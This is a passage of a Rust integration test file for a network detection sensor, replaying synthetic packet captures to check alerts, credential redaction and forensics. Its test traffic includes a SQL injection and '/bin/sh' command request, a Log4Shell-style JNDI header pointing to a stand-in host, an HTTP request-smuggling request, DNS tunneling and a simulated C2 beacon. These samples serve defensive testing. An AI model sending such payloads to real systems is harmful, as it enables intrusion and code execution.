//! Comprehensive end-to-end integration tests for `xdr-ndr-sensor`:
//! 1. `.pcap` & `.pcapng` E2E replay (SQLi, RCE, HTTP smuggling, JA4/TLS,
//!    DNS tunneling, SMB2 passive assets with zero Type-3 credential leak,
//!    PE file carving, Whisper encrypted beacon) + non-zero `Community ID v1` seed;
//! 2. DSSE-signed `APPLY_NETWORK_POLICY` hot-swap, `0600` persistence, rollback
//!    rejection, independent `policy_signer` enforcement, and boot-time tampered
//!    `network-policy.dsse.json` detection + default fallback + `Critical` `5020` alert;
//! 3. `FETCH_ARTIFACT` for `NETWORK_PCAP (5)` (with two-tier 85%/15% alert-pinned
//!    ring protection, per-flow cap, refcount pin deferred unlink, slash-bearing
//!    `community_id`, gzip & dedup short-circuit) and `NETWORK_EXTRACTED_FILE (6)`
//!    (strict 64-hex validation rejecting `../etc/passwd`, 302 redirect rejection);
//! 4. Host/app OpenC2 commands cleanly rejected with `Status::Unsupported`;
//! 5. Idle keepalive (`5001`, `xdr.keepalive = "true"`), multi-worker symmetric
//!    inner-flow sharding, and OTLP/HTTP zero-rejection ACK gating.

use std::fs;
use std::io::{self, Cursor, Read};
use std::net::{IpAddr, Ipv4Addr};
use std::path::PathBuf;
use std::pin::Pin;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use arc_swap::ArcSwap;
use ed25519_dalek::SigningKey;
use flate2::read::GzDecoder;
use prost::Message;
use sha2::{Digest, Sha256};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio_stream::Stream;
use tokio_stream::wrappers::{ReceiverStream, TcpListenerStream};

use xdr_netsec_engine::{
    AppProtocol, DpiRule, IP_PROTO_TCP, IP_PROTO_UDP, LinkType, NetSecPolicy, PacketMeta,
    PassiveMode, TlsHandshakeInfo, compute_ipv4_checksum, parse_tls_record_handshake,
};
use xdr_proto::dsse::{self, DsseDoc};
use xdr_proto::pb::agent_service_server::{AgentService, AgentServiceServer};
use xdr_proto::pb::command_result::Status;
use xdr_proto::pb::otel::collector::logs::v1::{
    ExportLogsPartialSuccess, ExportLogsServiceRequest, ExportLogsServiceResponse,
};
use xdr_proto::pb::{
    AgentChunk, ArtifactRequest, ArtifactSourceKind, Command, CommandKind, CommandResult,
    CommandResultAck, DownloadRequest, DsseEnvelope, EventPriority, HealthAck, HealthRequest,
    RegisterRequest, RegisterResponse,
};
use xdr_proto::{
    ControlMode, DataSinkKind, HttpEnrollResponse, HttpPollResponse, HttpReceiptsResponse,
    OpenC2Action, OpenC2CommandEnvelope, OpenC2Target, PAYLOAD_TYPE_OPENC2_COMMAND,
    PAYLOAD_TYPE_POLICY_BUNDLE, POLICY_KIND_NETWORK, PolicyBundlePayload, RoleKey, RootTrust,
    TrustState, community_id_v1,
};

use xdr_ndr_sensor::capture::pcap::{PcapReader, encode_classic_pcap, encode_pcapng};
use xdr_ndr_sensor::capture::{
    CaptureStats, CapturedPacket, PacketPoll, PacketSource, symmetric_inner_flow_shard,
};
use xdr_ndr_sensor::control::{
    ControlDispatcher, ControlLoopContext, DispatchOutcome, PolicyManager,
    jittered_keepalive_duration, maybe_emit_keepalive, run_grpc_control_loop,
    run_https_json_control_loop, run_keepalive_and_audit_loop,
};
use xdr_ndr_sensor::delivery::{
    DataExporter, SpoolQueue, build_resource_meta, enqueue_internal_event, persist_batch,
};
use xdr_ndr_sensor::forensics::{
    CarvedVault, ForensicsManager, PcapRing, UploadSecurityPolicy, is_valid_community_id_v1,
};
use xdr_ndr_sensor::health::{SensorHealth, now_unix_ms, now_unix_secs};
use xdr_ndr_sensor::pipeline::{
    process_packet_source, process_packet_source_multi_worker, replay_pcap_file,
};

struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        let base = std::env::temp_dir().join(format!("xdr-ndr-{tag}-{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&base).expect("create temp dir");
        let canon = fs::canonicalize(&base).unwrap_or(base);
        Self(canon)
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn hex_lower(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

// ---------------------------------------------------------------------------
// Packet Construction Helpers (RFC-compliant valid checksums!)
// ---------------------------------------------------------------------------

fn transport_checksum(src: [u8; 4], dst: [u8; 4], proto: u8, seg: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    sum += u32::from(u16::from_be_bytes([src[0], src[1]]));
    sum += u32::from(u16::from_be_bytes([src[2], src[3]]));
    sum += u32::from(u16::from_be_bytes([dst[0], dst[1]]));
    sum += u32::from(u16::from_be_bytes([dst[2], dst[3]]));
    sum += u32::from(proto);
    sum += seg.len() as u32;

    let mut i = 0;
    while i + 1 < seg.len() {
        sum += u32::from(u16::from_be_bytes([seg[i], seg[i + 1]]));
        i += 2;
    }
    if i < seg.len() {
        sum += u32::from(u16::from_be_bytes([seg[i], 0]));
    }
    while (sum >> 16) != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

#[allow(clippy::too_many_arguments)]
fn mk_tcp(
    src: [u8; 4],
    dst: [u8; 4],
    sport: u16,
    dport: u16,
    seq: u32,
    ack: u32,
    flags: u8,
    payload: &[u8],
) -> Vec<u8> {
    let mut seg = Vec::with_capacity(20 + payload.len());
    seg.extend_from_slice(&sport.to_be_bytes());
    seg.extend_from_slice(&dport.to_be_bytes());
    seg.extend_from_slice(&seq.to_be_bytes());
    seg.extend_from_slice(&ack.to_be_bytes());
    seg.push(5 << 4);
    seg.push(flags);
    seg.extend_from_slice(&65_535u16.to_be_bytes());
    seg.extend_from_slice(&0u16.to_be_bytes()); // checksum placeholder
    seg.extend_from_slice(&0u16.to_be_bytes());
    seg.extend_from_slice(payload);
    let csum = transport_checksum(src, dst, IP_PROTO_TCP, &seg);
    seg[16..18].copy_from_slice(&csum.to_be_bytes());
    seg
}

fn mk_udp(src: [u8; 4], dst: [u8; 4], sport: u16, dport: u16, payload: &[u8]) -> Vec<u8> {
    let len = (8 + payload.len()) as u16;
    let mut seg = Vec::with_capacity(usize::from(len));
    seg.extend_from_slice(&sport.to_be_bytes());
    seg.extend_from_slice(&dport.to_be_bytes());
    seg.extend_from_slice(&len.to_be_bytes());
    seg.extend_from_slice(&0u16.to_be_bytes());
    seg.extend_from_slice(payload);
    let csum = transport_checksum(src, dst, IP_PROTO_UDP, &seg);
    let csum = if csum == 0 { 0xffff } else { csum };
    seg[6..8].copy_from_slice(&csum.to_be_bytes());
    seg
}

fn mk_eth_ipv4(src: [u8; 4], dst: [u8; 4], proto: u8, id: u16, l4: &[u8]) -> Vec<u8> {
    let total_len = (20 + l4.len()) as u16;
    let mut ip = vec![0u8; 20];
    ip[0] = 0x45;
    ip[2..4].copy_from_slice(&total_len.to_be_bytes());
    ip[4..6].copy_from_slice(&id.to_be_bytes());
    ip[8] = 64;
    ip[9] = proto;
    ip[12..16].copy_from_slice(&src);
    ip[16..20].copy_from_slice(&dst);
    let csum = compute_ipv4_checksum(&ip);
    ip[10..12].copy_from_slice(&csum.to_be_bytes());

    let mut frame = Vec::with_capacity(14 + ip.len() + l4.len());
    frame.extend_from_slice(&[0x00, 0x11, 0x22, 0x33, 0x44, 0x55]);
    frame.extend_from_slice(&[0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb]);
    frame.extend_from_slice(&0x0800u16.to_be_bytes());
    frame.extend_from_slice(&ip);
    frame.extend_from_slice(l4);
    frame
}

fn wrap_tls_record(content_type: u8, payload: &[u8]) -> Vec<u8> {
    let mut rec = Vec::with_capacity(5 + payload.len());
    rec.push(content_type);
    rec.extend_from_slice(&[0x03, 0x03]);
    rec.extend_from_slice(&(payload.len() as u16).to_be_bytes());
    rec.extend_from_slice(payload);
    rec
}

fn build_tls_client_hello(sni: &str, alpn: &str, ciphers: &[u16]) -> Vec<u8> {
    let mut body = Vec::new();
    body.extend_from_slice(&[0x03, 0x03]); // legacy_version TLS 1.2
    body.extend_from_slice(&[0x11u8; 32]); // random
    body.push(0); // session_id_len
    body.extend_from_slice(&((ciphers.len() * 2) as u16).to_be_bytes());
    for c in ciphers {
        body.extend_from_slice(&c.to_be_bytes());
    }
    body.extend_from_slice(&[1, 0]); // compression methods: null

    let mut exts = Vec::new();
    // SNI extension (0x0000).
    let sni_b = sni.as_bytes();
    let mut sni_val = Vec::new();
    sni_val.extend_from_slice(&((sni_b.len() + 3) as u16).to_be_bytes());
    sni_val.push(0);
    sni_val.extend_from_slice(&(sni_b.len() as u16).to_be_bytes());
    sni_val.extend_from_slice(sni_b);
    exts.extend_from_slice(&0x0000u16.to_be_bytes());
    exts.extend_from_slice(&(sni_val.len() as u16).to_be_bytes());
    exts.extend_from_slice(&sni_val);

    // ALPN extension (0x0010).
    let alpn_b = alpn.as_bytes();
    let mut alpn_val = Vec::new();
    alpn_val.extend_from_slice(&((alpn_b.len() + 1) as u16).to_be_bytes());
    alpn_val.push(alpn_b.len() as u8);
    alpn_val.extend_from_slice(alpn_b);
    exts.extend_from_slice(&0x0010u16.to_be_bytes());
    exts.extend_from_slice(&(alpn_val.len() as u16).to_be_bytes());
    exts.extend_from_slice(&alpn_val);

    // supported_versions (0x002b) -> TLS 1.3.
    exts.extend_from_slice(&0x002bu16.to_be_bytes());
    exts.extend_from_slice(&3u16.to_be_bytes());
    exts.extend_from_slice(&[2, 0x03, 0x04]);

    body.extend_from_slice(&(exts.len() as u16).to_be_bytes());
    body.extend_from_slice(&exts);

    let mut hs = Vec::with_capacity(4 + body.len());
    hs.push(0x01); // ClientHello
    let len = body.len();
    hs.push(((len >> 16) & 0xff) as u8);
    hs.push(((len >> 8) & 0xff) as u8);
    hs.push((len & 0xff) as u8);
    hs.extend_from_slice(&body);
    wrap_tls_record(0x16, &hs)
}

fn build_tls_server_hello(cipher: u16) -> Vec<u8> {
    let mut body = Vec::new();
    body.extend_from_slice(&[0x03, 0x03]);
    body.extend_from_slice(&[0x22u8; 32]);
    body.push(0);
    body.extend_from_slice(&cipher.to_be_bytes());
    body.push(0);
    body.extend_from_slice(&0u16.to_be_bytes());

    let mut hs = Vec::with_capacity(4 + body.len());
    hs.push(0x02);
    let len = body.len();
    hs.push(((len >> 16) & 0xff) as u8);
    hs.push(((len >> 8) & 0xff) as u8);
    hs.push((len & 0xff) as u8);
    hs.extend_from_slice(&body);
    wrap_tls_record(0x16, &hs)
}

fn build_dns_query(tx_id: u16, qname: &str) -> Vec<u8> {
    let mut msg = Vec::new();
    msg.extend_from_slice(&tx_id.to_be_bytes());
    msg.extend_from_slice(&0x0100u16.to_be_bytes()); // standard query
    msg.extend_from_slice(&1u16.to_be_bytes()); // QDCOUNT = 1
    msg.extend_from_slice(&0u16.to_be_bytes());
    msg.extend_from_slice(&0u16.to_be_bytes());
    msg.extend_from_slice(&0u16.to_be_bytes());
    for label in qname.split('.') {
        msg.push(label.len() as u8);
        msg.extend_from_slice(label.as_bytes());
    }
    msg.push(0);
    msg.extend_from_slice(&16u16.to_be_bytes()); // TXT
    msg.extend_from_slice(&1u16.to_be_bytes()); // IN
    msg
}

fn build_smb2_ntlm_challenge_and_type3_packets(
    cli: [u8; 4],
    srv: [u8; 4],
    sport: u16,
    base_ts: u64,
) -> Vec<(u64, Vec<u8>)> {
    // Build SMB2 SESSION_SETUP response containing NTLMSSP Type-2 CHALLENGE
    // with UTF-16LE TargetInfo (NbComputerName = "DC01", DnsDomainName = "corp.local").
    let mut target_info = Vec::new();
    let computer_utf16: Vec<u8> = "DC01".encode_utf16().flat_map(u16::to_le_bytes).collect();
    target_info.extend_from_slice(&1u16.to_le_bytes()); // MsvAvNbComputerName
    target_info.extend_from_slice(&(computer_utf16.len() as u16).to_le_bytes());
    target_info.extend_from_slice(&computer_utf16);
    let domain_utf16: Vec<u8> = "corp.local"
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect();
    target_info.extend_from_slice(&4u16.to_le_bytes()); // MsvAvDnsDomainName
    target_info.extend_from_slice(&(domain_utf16.len() as u16).to_le_bytes());
    target_info.extend_from_slice(&domain_utf16);
    target_info.extend_from_slice(&0u32.to_le_bytes()); // MsvAvEOL

    let target_name_off = 56u32;
    let target_info_off = 56u32;
    let mut ntlm_t2 = vec![0u8; 56];
    ntlm_t2[0..8].copy_from_slice(b"NTLMSSP\0");
    ntlm_t2[8..12].copy_from_slice(&2u32.to_le_bytes()); // Type 2 CHALLENGE
    ntlm_t2[16..20].copy_from_slice(&target_name_off.to_le_bytes());
    // NTLMSSP_NEGOTIATE_UNICODE (0x0000_0001) | TARGET_INFO (0x0080_0000) | VERSION (0x0200_0000).
    ntlm_t2[20..24].copy_from_slice(&0x0280_0001u32.to_le_bytes());
    ntlm_t2[40..42].copy_from_slice(&(target_info.len() as u16).to_le_bytes());
    ntlm_t2[42..44].copy_from_slice(&(target_info.len() as u16).to_le_bytes());
    ntlm_t2[44..48].copy_from_slice(&target_info_off.to_le_bytes());
    ntlm_t2[48] = 10; // Windows Major 10
    ntlm_t2[49] = 0; // Minor 0
    ntlm_t2[50..52].copy_from_slice(&20348u16.to_le_bytes()); // Build 20348
    ntlm_t2.extend_from_slice(&target_info);

    // Wrap inside SMB2 SESSION_SETUP (command=1) response + 4-byte NetBIOS header.
    let mut smb_resp = vec![0u8; 64 + 8];
    smb_resp[0..4].copy_from_slice(b"\xfeSMB");
    smb_resp[4..6].copy_from_slice(&64u16.to_le_bytes());
    smb_resp[12..14].copy_from_slice(&1u16.to_le_bytes()); // SESSION_SETUP
    smb_resp[16..20].copy_from_slice(&1u32.to_le_bytes()); // Server-to-redirect flag
    smb_resp[64..66].copy_from_slice(&9u16.to_le_bytes()); // StructSize = 9
    smb_resp[68..70].copy_from_slice(&72u16.to_le_bytes()); // SecurityBufferOffset
    smb_resp[70..72].copy_from_slice(&(ntlm_t2.len() as u16).to_le_bytes());
    smb_resp.extend_from_slice(&ntlm_t2);
    let mut nb_resp = vec![0u8; 4];
    let rlen = smb_resp.len();
    nb_resp[1] = ((rlen >> 16) & 0xff) as u8;
    nb_resp[2] = ((rlen >> 8) & 0xff) as u8;
    nb_resp[3] = (rlen & 0xff) as u8;
    nb_resp.extend_from_slice(&smb_resp);

    // Also include a client Type-3 AUTHENTICATE containing a synthetic secret hash marker
    // to prove ZERO Type-3 credential bytes ever leak into OCSF 5001 events!
    let mut ntlm_t3 = vec![0u8; 64];
    ntlm_t3[0..8].copy_from_slice(b"NTLMSSP\0");
    ntlm_t3[8..12].copy_from_slice(&3u32.to_le_bytes());
    ntlm_t3.extend_from_slice(b"SECRET_NTLMV2_AUTH_HASH_DO_NOT_LEAK");
    let mut smb_req = vec![0u8; 64 + 24];
    smb_req[0..4].copy_from_slice(b"\xfeSMB");
    smb_req[4..6].copy_from_slice(&64u16.to_le_bytes());
    smb_req[12..14].copy_from_slice(&1u16.to_le_bytes());
    smb_req[64..66].copy_from_slice(&25u16.to_le_bytes());
    smb_req[76..78].copy_from_slice(&88u16.to_le_bytes());
    smb_req[78..80].copy_from_slice(&(ntlm_t3.len() as u16).to_le_bytes());
    smb_req.extend_from_slice(&ntlm_t3);
    let mut nb_req = vec![0u8; 4];
    let qlen = smb_req.len();
    nb_req[1] = ((qlen >> 16) & 0xff) as u8;
    nb_req[2] = ((qlen >> 8) & 0xff) as u8;
    nb_req[3] = (qlen & 0xff) as u8;
    nb_req.extend_from_slice(&smb_req);

    vec![
        (
            base_ts,
            mk_eth_ipv4(
                cli,
                srv,
                IP_PROTO_TCP,
                10,
                &mk_tcp(cli, srv, sport, 445, 100, 0, 0x02, b""),
            ),
        ),
        (
            base_ts + 1_000_000,
            mk_eth_ipv4(
                srv,
                cli,
                IP_PROTO_TCP,
                11,
                &mk_tcp(srv, cli, 445, sport, 500, 101, 0x12, b""),
            ),
        ),
        (
            base_ts + 2_000_000,
            mk_eth_ipv4(
                srv,
                cli,
                IP_PROTO_TCP,
                12,
                &mk_tcp(srv, cli, 445, sport, 501, 101, 0x18, &nb_resp),
            ),
        ),
        (
            base_ts + 3_000_000,
            mk_eth_ipv4(
                cli,
                srv,
                IP_PROTO_TCP,
                13,
                &mk_tcp(
                    cli,
                    srv,
                    sport,
                    445,
                    101,
                    501 + nb_resp.len() as u32,
                    0x18,
                    &nb_req,
                ),
            ),
        ),
    ]
}

fn sign_openc2_envelope(
    key: &SigningKey,
    agent_id: &str,
    action: OpenC2Action,
    target: OpenC2Target,
    key_epoch: u64,
    now_unix: i64,
) -> (String, xdr_proto::pb::DsseEnvelope) {
    let cmd_id = uuid::Uuid::new_v4().to_string();
    let env_payload = OpenC2CommandEnvelope {
        command_id: cmd_id.clone(),
        target_agent_id: agent_id.to_string(),
        issued_unix: now_unix - 5,
        expires_unix: now_unix + 3600,
        key_epoch,
        action,
        target,
        args: Default::default(),
    };
    let raw = serde_json::to_vec(&env_payload).expect("serialize openc2");
    (cmd_id, dsse::sign(PAYLOAD_TYPE_OPENC2_COMMAND, raw, key))
}

fn sign_network_policy_bundle(
    key: &SigningKey,
    scope: &str,
    policy: &NetSecPolicy,
    key_epoch: u64,
) -> xdr_proto::pb::DsseEnvelope {
    let raw_policy = serde_json::to_string(policy).expect("serialize policy");
    let bundle = PolicyBundlePayload {
        scope: scope.to_string(),
        policy_kind: POLICY_KIND_NETWORK.to_string(),
        policy_version: policy.policy_version,
        key_epoch,
        raw_policy,
    };
    let raw = serde_json::to_vec(&bundle).expect("serialize bundle");
    dsse::sign(PAYLOAD_TYPE_POLICY_BUNDLE, raw, key)
}

async fn spawn_mock_put_server(
    status_line: &'static str,
) -> (String, tokio::sync::oneshot::Receiver<(String, Vec<u8>)>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("addr");
    let (tx, rx) = tokio::sync::oneshot::channel();
    tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.expect("accept");
        let mut raw = Vec::new();
        let mut buf = [0u8; 4096];
        let header_end = loop {
            let n = sock.read(&mut buf).await.expect("read");
            if n == 0 {
                break None;
            }
            raw.extend_from_slice(&buf[..n]);
            if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                break Some(pos + 4);
            }
        }
        .expect("complete HTTP header");

        let head = String::from_utf8_lossy(&raw[..header_end]).into_owned();
        let content_len: usize = head
            .lines()
            .find_map(|l| {
                let (k, v) = l.split_once(':')?;
                k.trim()
                    .eq_ignore_ascii_case("content-length")
                    .then(|| v.trim().parse().ok())
                    .flatten()
            })
            .unwrap_or(0);
        while raw.len() < header_end + content_len {
            let n = sock.read(&mut buf).await.expect("read body");
            if n == 0 {
                break;
            }
            raw.extend_from_slice(&buf[..n]);
        }
        let body = raw[header_end..header_end + content_len].to_vec();
        let resp =
            format!("HTTP/1.1 {status_line}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n");
        let _ = sock.write_all(resp.as_bytes()).await;
        let _ = tx.send((head, body));
    });
    (format!("http://{addr}/evidence/upload?sig=test"), rx)
}

// ---------------------------------------------------------------------------
// Test 1: `.pcap` & `.pcapng` E2E Replay -> SQLi / RCE / Smuggling / JA4 /
//         DNS Tunnel / SMB2 Assets / PE Carve / Whisper Beacon + Seeded CID
// ---------------------------------------------------------------------------

#[test]
fn e2e_pcap_and_pcapng_replay_detects_full_attack_matrix_with_seeded_community_id() {
    let dir = TempDir::new("e2e-replay");
    let seed: u16 = 1337;

    // Prepare TLS ClientHello + compute its exact BSD-3-Clause JA4 fingerprint for TI.
    let tls_ch = build_tls_client_hello("c2.beacon.invalid", "h2", &[0x1301, 0x1302]);
    let expected_ja4 = match parse_tls_record_handshake(&tls_ch).expect("parse tls ch") {
        Some(TlsHandshakeInfo::ClientHello(ch)) => ch.ja4,
        other => panic!("expected ClientHello, got {other:?}"),
    };

    // Prepare carved PE payload.
    let mut pe_bytes = vec![0u8; 128];
    pe_bytes[0..4].copy_from_slice(b"MZ\x90\x00");
    pe_bytes[60..64].copy_from_slice(&64u32.to_le_bytes());
    pe_bytes[64..68].copy_from_slice(b"PE\0\0");
    let expected_pe_sha = hex_lower(&Sha256::digest(&pe_bytes));

    // Build policy extending baseline rules with JA4 & PE SHA-256 TI + custom seed.
    let mut policy = xdr_ndr_sensor::config::default_baseline_policy(seed);
    policy.shunt_after_bytes = 256;
    policy.whisper_min_packets = 16;
    policy.threat_intel.ja4.push(expected_ja4.clone());
    policy.threat_intel.sha256.push(expected_pe_sha.clone());
    let policy_path = dir.0.join("policy.json");
    fs::write(&policy_path, serde_json::to_string_pretty(&policy).unwrap()).unwrap();

    let mut packets: Vec<(u64, Vec<u8>)> = Vec::new();
    let mut ts = 1_700_000_000_000_000_000u64;

    // (1) HTTP SQLi + RCE + PE download flow.
    let cli1 = [10, 10, 1, 10];
    let srv1 = [10, 10, 2, 20];
    let sqli_rce_req = concat!(
        "GET /api/search?q=1'+UNION+SELECT+user,pass+FROM+users&cmd=/bin/sh HTTP/1.1\r\n",
        "Host: web.corp.local\r\n",
        "X-Api-Version: ${jndi:ldap://evil.invalid/a}\r\n\r\n"
    )
    .as_bytes();
    let mut pe_resp = format!(
        "HTTP/1.1 200 OK\r\nServer: Apache/2.4\r\nContent-Length: {}\r\n\r\n",
        pe_bytes.len()
    )
    .into_bytes();
    pe_resp.extend_from_slice(&pe_bytes);

    packets.push((
        ts,
        mk_eth_ipv4(
            cli1,
            srv1,
            IP_PROTO_TCP,
            1,
            &mk_tcp(cli1, srv1, 41001, 8080, 100, 0, 0x02, b""),
        ),
    ));
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            srv1,
            cli1,
            IP_PROTO_TCP,
            2,
            &mk_tcp(srv1, cli1, 8080, 41001, 500, 101, 0x12, b""),
        ),
    ));
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            cli1,
            srv1,
            IP_PROTO_TCP,
            3,
            &mk_tcp(cli1, srv1, 41001, 8080, 101, 501, 0x18, sqli_rce_req),
        ),
    ));
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            srv1,
            cli1,
            IP_PROTO_TCP,
            4,
            &mk_tcp(
                srv1,
                cli1,
                8080,
                41001,
                501,
                101 + sqli_rce_req.len() as u32,
                0x18,
                &pe_resp,
            ),
        ),
    ));
    ts += 10_000_000;

    // (2) HTTP Smuggling (conflicting Content-Length + Transfer-Encoding: chunked).
    let smuggle_req = b"POST /admin HTTP/1.1\r\nHost: web.corp.local\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n";
    packets.push((
        ts,
        mk_eth_ipv4(
            cli1,
            srv1,
            IP_PROTO_TCP,
            20,
            &mk_tcp(cli1, srv1, 41002, 80, 200, 0, 0x02, b""),
        ),
    ));
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            srv1,
            cli1,
            IP_PROTO_TCP,
            21,
            &mk_tcp(srv1, cli1, 80, 41002, 600, 201, 0x12, b""),
        ),
    ));
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            cli1,
            srv1,
            IP_PROTO_TCP,
            22,
            &mk_tcp(cli1, srv1, 41002, 80, 201, 601, 0x18, smuggle_req),
        ),
    ));
    ts += 10_000_000;

    // (3) DNS tunneling (high-entropy >24 char subdomain label).
    let dns_cli = [10, 10, 1, 55];
    let dns_srv = [8, 8, 8, 8];
    let tunnel_q = build_dns_query(0x4242, "a9f8k2m7q4z1x6v3b8n5c0p9w2r7t4y1.tun.evil.invalid");
    packets.push((
        ts,
        mk_eth_ipv4(
            dns_cli,
            dns_srv,
            IP_PROTO_UDP,
            30,
            &mk_udp(dns_cli, dns_srv, 53000, 53, &tunnel_q),
        ),
    ));
    ts += 10_000_000;

    // (4) SMB2 NTLM Type-2 CHALLENGE passive asset discovery + Type-3 (must NOT leak!).
    packets.extend(build_smb2_ntlm_challenge_and_type3_packets(
        [10, 10, 1, 77],
        [10, 10, 2, 77],
        49152,
        ts,
    ));
    ts += 20_000_000;

    // (5) TLS JA4 TI match + Whisper periodic encrypted C2 beacon after Retina shunt.
    let c2_cli = [10, 10, 1, 99];
    let c2_srv = [198, 51, 100, 44];
    let tls_sh = build_tls_server_hello(0x1301);
    let app_init = wrap_tls_record(0x17, &[0xbb; 300]);
    let mut c_seq = 1000u32;
    let mut s_seq = 2000u32;

    packets.push((
        ts,
        mk_eth_ipv4(
            c2_cli,
            c2_srv,
            IP_PROTO_TCP,
            40,
            &mk_tcp(c2_cli, c2_srv, 54321, 443, c_seq, 0, 0x02, b""),
        ),
    ));
    c_seq += 1;
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            c2_srv,
            c2_cli,
            IP_PROTO_TCP,
            41,
            &mk_tcp(c2_srv, c2_cli, 443, 54321, s_seq, c_seq, 0x12, b""),
        ),
    ));
    s_seq += 1;
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            c2_cli,
            c2_srv,
            IP_PROTO_TCP,
            42,
            &mk_tcp(c2_cli, c2_srv, 54321, 443, c_seq, s_seq, 0x18, &tls_ch),
        ),
    ));
    c_seq += tls_ch.len() as u32;
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            c2_srv,
            c2_cli,
            IP_PROTO_TCP,
            43,
            &mk_tcp(c2_srv, c2_cli, 443, 54321, s_seq, c_seq, 0x18, &tls_sh),
        ),
    ));
    s_seq += tls_sh.len() as u32;
    ts += 1_000_000;
    // Bidirectional ApplicationData triggers R-L4-06 shunting (> 256B).
    packets.push((
        ts,
        mk_eth_ipv4(
            c2_cli,
            c2_srv,
            IP_PROTO_TCP,
            44,
            &mk_tcp(c2_cli, c2_srv, 54321, 443, c_seq, s_seq, 0x18, &app_init),
        ),
    ));
    c_seq += app_init.len() as u32;
    ts += 1_000_000;
    packets.push((
        ts,
        mk_eth_ipv4(
            c2_srv,
            c2_cli,
            IP_PROTO_TCP,
            45,
            &mk_tcp(c2_srv, c2_cli, 443, 54321, s_seq, c_seq, 0x18, &app_init),
        ),
    ));
    s_seq += app_init.len() as u32;

    // 10 bidirectional periodic encrypted C2 beacon exchanges (C2S + S2C) with slight jitter.
    let jitters: [i64; 10] = [0, 40, -50, 60, -30, 50, -40, 30, -55, 20];
    for (idx, &jit) in jitters.iter().enumerate() {
        let req_beacon = wrap_tls_record(0x17, &vec![0x55u8; 120 + (idx % 3) * 8]);
        packets.push((
            ts,
            mk_eth_ipv4(
                c2_cli,
                c2_srv,
                IP_PROTO_TCP,
                100 + idx as u16,
                &mk_tcp(c2_cli, c2_srv, 54321, 443, c_seq, s_seq, 0x18, &req_beacon),
            ),
        ));
        c_seq += req_beacon.len() as u32;
        ts += 15_000_000;
        let resp_beacon = wrap_tls_record(0x17, &vec![0x66u8; 240 + (idx % 4) * 12]);
        packets.push((
            ts,
            mk_eth_ipv4(
                c2_srv,
                c2_cli,
                IP_PROTO_TCP,
                200 + idx as u16,
                &mk_tcp(c2_srv, c2_cli, 443, 54321, s_seq, c_seq, 0x18, &resp_beacon),
            ),
        ));
        s_seq += resp_beacon.len() as u32;
        ts += ((1_000 + jit) as u64) * 1_000_000;
    }

    let refs: Vec<(u64, &[u8])> = packets.iter().map(|(t, d)| (*t, d.as_slice())).collect();
    let pcap_bytes = encode_classic_pcap(LinkType::Ethernet, true, &refs).unwrap();
    let pcapng_bytes = encode_pcapng(LinkType::Ethernet, false, 9, &refs);

    let pcap_path = dir.0.join("attack.pcap");
    let pcapng_path = dir.0.join("attack.pcapng");
    fs::write(&pcap_path, &pcap_bytes).unwrap();
    fs::write(&pcapng_path, &pcapng_bytes).unwrap();

    let expected_http_cid = community_id_v1(
        seed,
        IP_PROTO_TCP,
        IpAddr::V4(Ipv4Addr::from(cli1)),
        IpAddr::V4(Ipv4Addr::from(srv1)),
        41001,
        8080,
    );
    let unseeded_http_cid = community_id_v1(
        0,
        IP_PROTO_TCP,
        IpAddr::V4(Ipv4Addr::from(cli1)),
        IpAddr::V4(Ipv4Addr::from(srv1)),
        41001,
        8080,
    );
    assert_ne!(expected_http_cid, unseeded_http_cid);

    for (label, cap_path) in [("pcap", &pcap_path), ("pcapng", &pcapng_path)] {
        let out_jsonl = dir.0.join(format!("out-{label}.jsonl"));
        let ring = PcapRing::open(
            &dir.0.join(format!("ring-{label}")),
            1024 * 1024,
            256 * 1024,
        )
        .unwrap();
        let vault = CarvedVault::open(&dir.0.join(format!("vault-{label}")), 1024 * 1024).unwrap();
        let forensics = ForensicsManager::new(
            ring,
            vault,
            dir.0.join(format!("stage-{label}")),
            UploadSecurityPolicy::local_test_loopback(),
        )
        .unwrap();

        let summary = replay_pcap_file(
            cap_path,
            Some(&policy_path),
            Some(&out_jsonl),
            seed,
            Some(&forensics),
        )
        .expect("replay succeeds");

        assert_eq!(summary.packets, packets.len() as u64, "{label}");
        assert!(summary.carved_files >= 1, "{label}: PE must be carved");
        assert!(
            summary.asset_claims >= 1,
            "{label}: SMB2/HTTP assets must be extracted"
        );

        let jsonl_text = fs::read_to_string(&out_jsonl).unwrap();
        assert!(
            !jsonl_text.contains("SECRET_NTLMV2_AUTH_HASH_DO_NOT_LEAK"),
            "{label}: Type-3 NTLM auth hash must NEVER appear in telemetry"
        );

        let rows: Vec<serde_json::Value> = jsonl_text
            .lines()
            .map(|l| serde_json::from_str(l).expect("valid single-line JSONL"))
            .collect();
        assert!(!rows.is_empty());

        let has_rule = |rid: &str| {
            rows.iter().any(|r| {
                r["class_uid"] == 2004
                    && r["xdr"]["attributes"]["rule_id"].as_str() == Some(rid)
                    && r["xdr"]["priority"].as_str() == Some("critical")
            })
        };

